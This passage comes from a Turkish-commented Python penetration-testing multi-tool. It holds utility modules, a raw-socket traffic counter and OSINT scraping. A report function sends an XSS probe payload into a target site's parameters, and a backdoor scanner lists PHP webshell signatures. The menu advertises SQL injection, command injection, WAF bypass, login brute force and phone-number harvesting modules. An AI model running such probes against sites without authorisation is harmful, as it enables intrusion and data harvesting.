    sifre = "".join(random.SystemRandom().choice(havuz) for _ in range(uzunluk))
    entropi = uzunluk * math.log2(len(havuz))
    print(f"  {Fore.GREEN}[+] Sifre: {sifre}")
    print(f"  {Fore.BLUE}[i] Entropi: {entropi:.0f} bit "
          f"({ 'COK GUCLU' if entropi > 100 else 'GUCLU' if entropi > 60 else 'ZAYIF' })")
    girdi = sor("Mevcut sifreni olcer misin? (bosa gec)")
    if girdi:
        puan = min(4, sum(bool(re.search(d, girdi)) for d in
                          (r"[a-z]", r"[A-Z]", r"\d", r"[^\w\s]")) +
                   (1 if len(girdi) >= 12 else 0))
        print(f"  {Fore.CYAN}[i] Guclulik: {['COK ZAYIF', 'ZAYIF', 'ORTA', 'IYI', 'GUCLU'][puan]}")


def encoder_decoder():
    """[36] Encoder/Decoder (base64/hex/url)"""
    baslik("ENCODER / DECODER")
    metin = sor("Metin")
    print(f"  {Fore.GREEN}[+] Base64 encode : {base64.b64encode(metin.encode()).decode()}")
    print(f"  {Fore.GREEN}[+] Base64 decode : ", end="")
    try:
        print(base64.b64decode(metin).decode(errors="replace"))
    except Exception:
        print("(gecerli base64 degil)")
    print(f"  {Fore.GREEN}[+] Hex           : {metin.encode().hex()}")
    print(f"  {Fore.GREEN}[+] URL encode    : {urlencode({'q': metin})[2:]}")
    from urllib.parse import unquote
    print(f"  {Fore.GREEN}[+] URL decode    : {unquote(metin)}")
    print(f"  {Fore.GREEN}[+] SHA-256       : {hashlib.sha256(metin.encode()).hexdigest()}")


def subnet_hesapla():
    """[37] IPv4 subnet hesaplayici"""
    baslik("SUBNET HESAPLAYICI")
    cidr = sor("CIDR (orn 192.168.1.0/24)")
    try:
        import ipaddress
        ag = ipaddress.ip_network(cidr, strict=False)
        print(f"  {Fore.GREEN}[+] Ag       : {ag.network_address}")
        print(f"      Broadcast: {ag.broadcast_address}")
        print(f"      Maske    : {ag.netmask}")
        print(f"      Host sayisi: {ag.num_addresses - 2}")
        print(f"      Ilk/Son host: {list(ag.hosts())[0]} ... {list(ag.hosts())[-1]}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def traceroute_():
    """[38] Traceroute (sistem araci)"""
    baslik("TRACEROUTE")
    hedef = sor("Hedef (domain/IP)")
    cmd = ["tracert", hedef] if os.name == "nt" else ["traceroute", hedef]
    try:
        out = subprocess.run(cmd, capture_output=True, text=True, timeout=90)
        print(out.stdout or out.stderr)
    except FileNotFoundError:
        print(Fore.YELLOW + "[-] traceroute yok; 'traceroute -n' ile deneyin veya root gerekir")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def hiz_testi():
    """[39] Basit internet hiz testi (indirme)"""
    baslik("HIZ TESTI (indirme)")
    print(Fore.CYAN + "[*] 5 MB test dosyasi indiriliyor...")
    try:
        t0 = time.time()
        r = session.get("http://speedtest.tele2.net/5MB.zip", timeout=60, stream=True)
        bayt = 0
        for parca in r.iter_content(65536):
            bayt += len(parca)
        sn = time.time() - t0
        mbps = bayt * 8 / sn / 1e6
        print(f"  {Fore.GREEN}[+] {bayt/1e6:.1f} MB / {sn:.1f} sn = {mbps:.1f} Mbps")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def trafik_istatistik():
    """[40] Host bazli trafik sayaci (root, AF_PACKET)"""
    baslik("TRAFIK ISTATISTIK (root)")
    if os.name != "nt" and hasattr(os, "geteuid") and os.geteuid() != 0:
        print(Fore.RED + "[!] Root gerekli (tsu).")
        return
    _, _, iface = ag_bilgisi()
    sure = int(sor("Sure sn [30]") or "30")
    print(Fore.CYAN + f"[*] {iface} uzerinde {sure}sn sayac...")
    try:
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(0x0003))
        s.bind((iface, 0))
    except Exception as e:
        print(Fore.RED + f"[!] {e}")
        return
    sayac = {}
    bitis = time.time() + sure
    while time.time() < bitis:
        r, _, _ = select.select([s], [], [], 0.5)
        if not r:
            continue
        frame = s.recv(65535)
        try:
            if len(frame) < 34 or struct.unpack("!H", frame[12:14])[0] != 0x0800:
                continue
            ip_pkt = frame[14:]
            src = ip_str(ip_pkt[12:16])
            d = sayac.setdefault(src, {"pkt": 0, "bayt": 0})
            d["pkt"] += 1
            d["bayt"] += len(frame)
        except Exception:
            continue
    s.close()
    print(f"\n  {'IP':<16}{'Paket':>8}{'KB':>10}")
    print("  " + "-" * 34)
    for src in sorted(sayac, key=lambda x: -sayac[x]["bayt"]):
        d = sayac[src]
        print(f"  {src:<16}{d['pkt']:>8}{d['bayt']/1024:>10.1f}")


def whois_sorgu():
    """[41] Whois (RDAP)"""
    baslik("WHOIS (RDAP)")
    domain = sor("Domain").replace("http://", "").replace("https://", "").split("/")[0]
    try:
        r = session.get(f"https://rdap.org/domain/{domain}", timeout=15)
        if r.status_code != 200:
            print(Fore.YELLOW + f"[-] RDAP yanit: {r.status_code}")
            return
        d = r.json()
        for ev in d.get("events", []):
            print(f"  {Fore.GREEN}[+] {ev.get('eventAction')}: {str(ev.get('eventDate'))[:10]}")
        for ent in d.get("entities", []):
            if "registrar" in ent.get("roles", []):
                v = ent.get("vcardArray")
                ad = v[1][1][3] if v and len(v[1]) > 1 else "?"
                print(f"  {Fore.CYAN}[i] Registrar: {ad}")
        print(f"  {Fore.BLUE}[i] Durum: {', '.join(d.get('status', []))}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def rapor_json():
    """[42] Tarama ozetini JSON rapor olarak kaydet"""
    baslik("RAPOR CIKTISI (JSON)")
    hedef = hedef_normalizle(sor("Hedef URL"))
    rapor = {"hedef": hedef, "tarih": datetime.now().isoformat(), "bulgular": []}
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        rapor["http_durum"] = r.status_code
        rapor["sunucu"] = r.headers.get("Server", "gizli")
        rapor["eksik_basliklar"] = [b for b in ("Strict-Transport-Security",
            "Content-Security-Policy", "X-Frame-Options", "X-Content-Type-Options",
            "Referrer-Policy") if b not in r.headers]
        p, params = param_ayikla(hedef)
        if params:
            xss_pl = "<script>alert(1)</script>"
            for ad, _ in params:
                rr = session.get(degistir_gonder(p, params, ad, xss_pl), timeout=TIMEOUT)
                if xss_pl in rr.text:
                    rapor["bulgular"].append({"tip": "XSS", "param": ad, "severity": "yuksek"})
        dosya = f"MarkOs_rapor_{datetime.now():%Y%m%d_%H%M}.json"
        with open(dosya, "w") as f:
            json.dump(rapor, f, indent=2, ensure_ascii=False)
        print(Fore.GREEN + f"[+] Rapor kaydedildi: {dosya}")
        print(json.dumps(rapor, indent=2, ensure_ascii=False)[:1500])
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


# ============================================================
#  AG YARDIMCILARI (NetGuard'tan)
# ============================================================
def ag_bilgisi():
    ip, gw, iface = "127.0.0.1", None, "wlan0"
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
    except Exception:
        pass
    try:
        with open("/proc/net/route") as f:
            next(f)
            for line in f:
                q = line.split()
                if len(q) >= 3 and q[1] == "00000000" and q[2] != "00000000":
                    iface = q[0]
                    gw = ".".join(str(int(q[2][i:i + 2], 16)) for i in (6, 4, 2, 0))
                    break
    except Exception:
        pass
    if not gw and ip.count(".") == 3:
        gw = ".".join(ip.split(".")[:3]) + ".1"
    return ip, gw, iface


def ap_bssid_bul(iface, gw):
    try:
        out = subprocess.check_output(["iw", "dev", iface, "link"], text=True,
                                      stderr=subprocess.DEVNULL)
        m = re.search(r"Connected to ([0-9a-fA-F:]{17})", out)
        if m:
            return m.group(1).lower()
    except Exception:
        pass
    if gw:
        try:
            with open("/proc/net/arp") as f:
                next(f)
                for line in f:
                    q = line.split()
                    if q and q[0] == gw:
                        return q[3].lower()
        except Exception:
            pass
    return None


VENDORS = {
    "00:1a:11": "Google", "3c:5a:b4": "Google", "00:1b:63": "Apple",
    "ac:de:48": "Apple", "08:00:27": "VirtualBox", "00:50:56": "VMware",
    "b8:27:eb": "RaspberryPi", "dc:a6:32": "RaspberryPi",
    "c8:d3:a3": "TP-Link", "50:c7:bf": "TP-Link", "18:e8:29": "Xiaomi",
    "64:09:80": "Xiaomi", "00:1d:7e": "Cisco", "9c:b6:d0": "Samsung",
}


def vendor(mac):
    return VENDORS.get((mac or "?").lower()[:8], "Bilinmiyor")


def ip_str(b):
    return ".".join(str(x) for x in b)


import select  # trafik_istatistik icin


# ============================================================
#  SIMULASYON MODULLERI (10, 11)
# ============================================================

def ddos_simulasyon():
    baslik("DDoS SIMULASYONU (Model — Trafik Gonderilmez)")
    print(Fore.RED + " [!] Bu modul simulasyondur. Aga istek GONDERILMEZ.")
    _hedef = sor("Simulasyon hedefi (kayit amacli)")
    bot_sayisi = int(sor("Bot sayisi [500]") or "500")
    botlar, kilit = [], threading.Lock()

    def bot(bid):
        for _ in range(100):
            time.sleep(0.005)
            with kilit:
                botlar.append((bid, time.time()))

    ts = [threading.Thread(target=bot, args=(b,), daemon=True)
          for b in range(min(bot_sayisi, 50))]
    t0 = time.time()
    for t in ts: t.start()
    for t in ts: t.join()
    print(Fore.GREEN + f"[+] Simulasyon: {len(botlar)} model istek ({time.time()-t0:.1f} sn)")
    print(Fore.BLUE + f"[i] Teorik RPS: {bot_sayisi * 200}")
    print(Fore.YELLOW + "[i] DDoS araci dagitmak TCK 244 kapsaminda suctur.")


def ss7_simulasyon():
    baslik("SS7 / GSM SIMULASYONU (Model)")
    print(Fore.RED + " [!] Bu modul GERCEK SS7 saldirisi DEGILDIR — egitim modeli.")
    print(Fore.BLUE + "\n[i] SS7 saldiri vektorleri (teorik):")
    print("     1. SRI-SM SMS yonlendirme — abonenin SMS'ini farkli SMSC'ye cekmek")
    print("     2. UpdateLocation — abonenin kaydini baska VLR'ye tasiyip cagriya araya girmek")
    print("     3. ProvideSubscriberInfo — IMSI/lokasyon sorgusu")
    print(Fore.YELLOW + "\n[!] Gerekli altyapi: operator seviyesi SS7/TCAP erisimi (GT adresi).")
    print("[!] Bireysel erisim yoktur; gercek saldiri ciddi suc.")
    print(Fore.CYAN + "\n[*] Simulasyon ciktisi:")
    for i, (vek, etk) in enumerate([
            ("SRI-SM SMS yonlendirme", "2FA SMS ele gecirilebilir"),
            ("UpdateLocation cagri araya girme", "Sesli cagri dinlenebilir"),
            ("ProvideSubscriberInfo", "IMSI + hucre duzeyinde konum sizar")], 1):
        print(f"     {i}. {vek:<34} -> {etk}")
        time.sleep(0.4)


def backdoor_analiz():
    baslik("BACKDOOR ANALIZ (yerel imza taramasi)")
    dizin = sor("Taranacak dizin")
    imzalar = [
        (r"eval\s*\(\s*\$_(GET|POST|REQUEST|COOKIE)", "eval() + user input (webshell)"),
        (r"system\s*\(\s*\$_", "system() + user input"),
        (r"shell_exec\s*\(", "shell_exec kullanimi"),
        (r"base64_decode\s*\(\s*['\"][A-Za-z0-9+/=]{50,}", "buyuk base64 decode"),
        (r"gzinflate\s*\(\s*base64_decode", "gzinflate+base64 webshell"),
        (r"preg_replace\s*\([^,]*['\"]/e", "preg_replace /e kod calistirma"),
        (r"assert\s*\(\s*\$_", "assert + user input"),
        (r"create_function", "create_function (eski/guvensiz)"),
    ]
    bulundu = 0
    for kok, _d, dosyalar in os.walk(dizin):
        for d in dosyalar:
            if not d.endswith((".php", ".phtml", ".php5", ".jsp", ".asp", ".aspx")):
                continue
            yol = os.path.join(kok, d)
            try:
                icerik = open(yol, "r", errors="ignore").read()
            except Exception:
                continue
            for desen, aciklama in imzalar:
                if re.search(desen, icerik):
                    bulundu += 1
                    print(f"  {Fore.RED}[!] {yol}\n       -> {aciklama}")
    print(Fore.GREEN + "[+] Imza bulunamadi" if not bulundu
          else Fore.YELLOW + f"\n[i] {bulundu} uyari — manuel incele gerekli")


# ============================================================
#  MENU & MAIN
# ============================================================
MODULLER = {
    "1":  ("Acik Tespiti (Path Enum)", acik_tespiti),
    "2":  ("Pentest Yuk Testi (limitli)", yuk_testi),
    "3":  ("Subdomain Analizi", subdomain_analiz),
    "4":  ("Sizma Testi Footprint", sizma_testi),
    "5":  ("Adli Bilisim (yerel)", adli_bilisim),
    "6":  ("XSS Injection", xss_injection),
    "7":  ("SQLI Injection", sqli_injection),
    "8":  ("CSRF Denetim", csrf_denetim),
    "9":  ("Command Injection", command_exploit),
    "10": ("DDoS (SIMULASYON)", ddos_simulasyon),
    "11": ("SS7-GSM (SIMULASYON)", ss7_simulasyon),
    "12": ("WAF Bypass", waf_bypass),
    "13": ("OSINT Bilgi Toplama", osint_araclari),
    "14": ("Zafiyet Tarama", zafiyet_tarama),
    "15": ("Backdoor Analiz", backdoor_analiz),
    "16": ("Kolay Cihaz Dusur (root)", kolay_dusur),
    # ---- YENI 26 MODUL ----
    "17": ("DNS Kayitlari (DoH)", dns_kayitlari),
    "18": ("IP Geo Lokasyon", ip_geo),
    "19": ("HTTP Metod Denetimi", http_metod),
    "20": ("Dizin Bruteforce", dizin_bruteforce),
    "21": ("Tam Port Tarama (1-1024)", tam_port_tarama),
    "22": ("Banner Grabber", banner_grab),
    "23": ("HTTP Login Denemesi (lab)", http_login_brute),
    "24": ("Open Redirect Testi", open_redirect),
    "25": ("LFI / Path Traversal", lfi_test),
    "26": ("Cookie Guvenlik Denetimi", cookie_denetim),
    "27": ("CMS Tespiti", cms_tespit),
    "28": ("WordPress Enum", wordpress_enum),
    "29": ("Sitemap Analizi", sitemap_analiz),
    "30": ("Telefon Numarasi Hasat", telefon_hasat),
    "31": ("MAC Vendor Sorgu", mac_vendor_sorgu),
    "32": ("Sertifika Bitis Monitoru", sertifika_monitor),
    "33": ("Hash Kirici (sozluk)", hash_kirici),
    "34": ("Hash Tip Tanici", hash_tanici),
    "35": ("Sifre Uretici/Olcer", sifre_uretici),
    "36": ("Encoder/Decoder", encoder_decoder),
    "37": ("Subnet Hesaplayici", subnet_hesapla),
    "38": ("Traceroute", traceroute_),
    "39": ("Hiz Testi", hiz_testi),
    "40": ("Trafik Istatistik (root)", trafik_istatistik),
    "41": ("Whois (RDAP)", whois_sorgu),
    "42": ("JSON Rapor Ciktisi", rapor_json),
}


def osint_araclari():
    baslik("OSINT - ACIK KAYNAK ISTIHBARATI")
    hedef = hedef_normalizle(sor("Hedef URL"))
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        html = r.text
        epostalar = set(re.findall(r"[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}", html))
        if epostalar:
            print(f"  {Fore.GREEN}[+] E-postalar: {', '.join(sorted(epostalar)[:10])}")
        else:
            print(Fore.YELLOW + "[-] E-posta yok")
        yorumlar = [c.strip() for c in re.findall(r"<!--(.*?)-->", html, re.DOTALL)
                    if len(c.strip()) > 5][:5]
        for i, c in enumerate(yorumlar, 1):
            print(f"  {Fore.GREEN}[+] Yorum {i}: {c[:70].replace(chr(10), ' ')}")
        gen = re.search(r'<meta[^>]+name=["\']generator["\'][^>]+content=["\'](.*?)["\']',
                        html, re.IGNORECASE)
        if gen:
            print(f"  {Fore.GREEN}[+] Generator: {gen.group(1)}")
        for s in list(set(re.findall(r"https?://(?:twitter|x|facebook|instagram|linkedin)\.com/[\w./-]+", html)))[:5]:
            print(f"  {Fore.CYAN}[~] Sosyal: {s}")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def zafiyet_tarama():
    baslik("ZAFIYET TARAMA")
    hedef = hedef_normalizle(sor("Hedef URL"))
    host = urlparse(hedef).netloc.split(":")[0]
    try:
        r = session.get(hedef, timeout=TIMEOUT)
        print(f"  {Fore.BLUE}[i] HTTP {r.status_code} | Server: {r.headers.get('Server', 'gizli')}")
        eksik = [b for b in ("Strict-Transport-Security", "Content-Security-Policy",
                             "X-Frame-Options", "X-Content-Type-Options",
                             "Referrer-Policy") if b not in r.headers]
        if eksik:
            print(f"  {Fore.RED}[!] Eksik basliklar: {', '.join(eksik)}")
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            with socket.create_connection((host, 443), timeout=5) as s:
                with ctx.wrap_socket(s, server_hostname=host) as ss:
                    print(f"  {Fore.GREEN}[+] TLS: {ss.version()} | {ss.cipher()[0]}")
        except Exception:
            print(Fore.YELLOW + "[-] TLS (443) acik degil")
        surum = re.search(r"PHP/(\d+\.\d+)", r.headers.get("X-Powered-By", ""))
        if surum and float(surum.group(1)) < 8.0:
            print(f"  {Fore.YELLOW}[!] PHP {surum.group(1)} eski surum")
    except Exception as e:
        print(Fore.RED + f"[!] {e}")


def menu():
    print(Fore.BLUE + "\n --- Savunma & Kesif ---")
    for k in ("1", "2", "3", "4", "5"):
        print(Fore.GREEN + f" [{k}] {MODULLER[k][0]}")
    print(Fore.RED + "\n --- Sizma/Saldiri Tespit & Simulasyon ---")
    for k in ("6", "7", "8", "9", "10", "11", "12", "16"):
        print(Fore.GREEN + f" [{k}] {MODULLER[k][0]}")
    print(Fore.MAGENTA + "\n --- Web Zafiyet & Enum ---")
    for k in ("13", "14", "15", "17", "20", "21", "22", "23", "24", "25",
              "26", "27", "28", "29", "30", "31"):
        print(Fore.GREEN + f" [{k}] {MODULLER[k][0]}")
    print(Fore.CYAN + "\n --- Ag & Yardimci & Rapor ---")
    for k in ("18", "19", "32", "33", "34", "35", "36", "37", "38", "39",
              "40", "41", "42"):
        print(Fore.GREEN + f" [{k}] {MODULLER[k][0]}")
    print(Fore.RED + " [0] exit")


def main():
    while True:
        temizle()
        banner()
        menu()
        secenek = input(f"\n{Fore.YELLOW} Lutfen Bir Secenek Seciniz: ").strip()
        if secenek == "0":
            print(Fore.YELLOW + "Cikis yapiliyor...")
            break
        elif secenek in MODULLER:
            try:
                MODULLER[secenek][1]()
            except KeyboardInterrupt:
                print(Fore.CYAN + "\n[i] Iptal edildi.")
            except Exception as e:
                print(Fore.RED + f"[!] Hata: {e}")
            input(f"\n{Fore.CYAN} Menuden devam icin ENTER...")
        else:
            print(Fore.RED + "Gecersiz secim!")
            time.sleep(1)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] CTRL+C ile iptal edildi.")
        sys.exit(0)
